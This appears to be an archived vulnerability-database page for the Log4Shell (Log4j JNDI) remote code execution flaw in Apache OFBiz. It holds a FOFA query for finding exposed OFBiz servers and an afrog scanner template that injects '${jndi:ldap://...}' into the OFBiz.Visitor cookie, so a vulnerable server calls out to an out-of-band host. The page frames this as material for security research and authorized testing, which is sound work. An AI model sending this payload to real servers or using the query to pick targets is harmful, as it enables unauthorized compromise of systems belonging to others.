---
title: 'apache-ofbiz-log4j-rce-temp: Apache OFBiz Log4j JNDI RCE'
cve: ''
severity: 高危
type: ''
vendor: apache
product: Apache OFBiz
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/apache-ofbiz-log4j-rce-temp.yaml
biupoc_url: https://poc.biu.life/ti/15NAtIWf7XUkNzFmIOHyzkP4ZWqrzknVBkTh3c1h37ejwwKVURoY6i_eK-1QTEiYsQUzFVs4pEQzORHnUW4Z1k1gQBLN5PD0iqw
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-ofbiz-log4j-rce.yaml
- https://www.invicti.com/web-application-vulnerabilities/apache-ofbiz-log4shell-rce
- https://www.acunetix.com/vulnerabilities/web/apache-ofbiz-log4shell-rce/
- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_ofbiz_log4j_rce/
- https://github.com/vishal12300/all_nuclei_templatess/blob/main/apache-ofbiz-log4j-rce.yaml
- https://www.youtube.com/watch?v=Xq8SaB_uwKg
- https://www.picussecurity.com/resource/blog/simulating-and-preventing-cve-2021-44228-apache-log4j-rce-exploits
---

# apache-ofbiz-log4j-rce-temp: Apache OFBiz Log4j JNDI RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/15NAtIWf7XUkNzFmIOHyzkP4ZWqrzknVBkTh3c1h37ejwwKVURoY6i_eK-1QTEiYsQUzFVs4pEQzORHnUW4Z1k1gQBLN5PD0iqw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Apache OFBiz
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="Apache_OFBiz"

## PoC

```yaml
id: apache-ofbiz-log4j-rce-temp

info:
  name: Apache OFBiz Log4j JNDI RCE
  author: pdteam
  severity: critical
  verified: true
  description: |
    Fofa: app="Apache_OFBiz"
  tags: apache,ofbiz,log4j,rce,jndi
  created: 2023/07/02

set:
  oob: oob()
  oobDNS: oob.DNS
rules:
  r0:
    request:
      method: GET
      path: /webtools/control/main
      headers:
        Cookie: OFBiz.Visitor=${jndi:ldap://{{oobDNS}}}
    expression: oobCheck(oob, oob.ProtocolDNS, 3)
expression: r0()
```

独立文件：[`pocs/2025/2025_apache-ofbiz-log4j-rce-temp-apache-ofbiz-log4j-jndi-rce.yaml`](../../pocs/2025/2025_apache-ofbiz-log4j-rce-temp-apache-ofbiz-log4j-jndi-rce.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/apache-ofbiz-log4j-rce-temp.yaml
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/apache/apache-ofbiz-log4j-rce.yaml
- https://www.invicti.com/web-application-vulnerabilities/apache-ofbiz-log4shell-rce
- https://www.acunetix.com/vulnerabilities/web/apache-ofbiz-log4shell-rce/
- https://docs.escape.tech/documentation/platform/vulnerabilities/apache_ofbiz_log4j_rce/
- https://github.com/vishal12300/all_nuclei_templatess/blob/main/apache-ofbiz-log4j-rce.yaml
- https://www.youtube.com/watch?v=Xq8SaB_uwKg
- https://www.picussecurity.com/resource/blog/simulating-and-preventing-cve-2021-44228-apache-log4j-rce-exploits
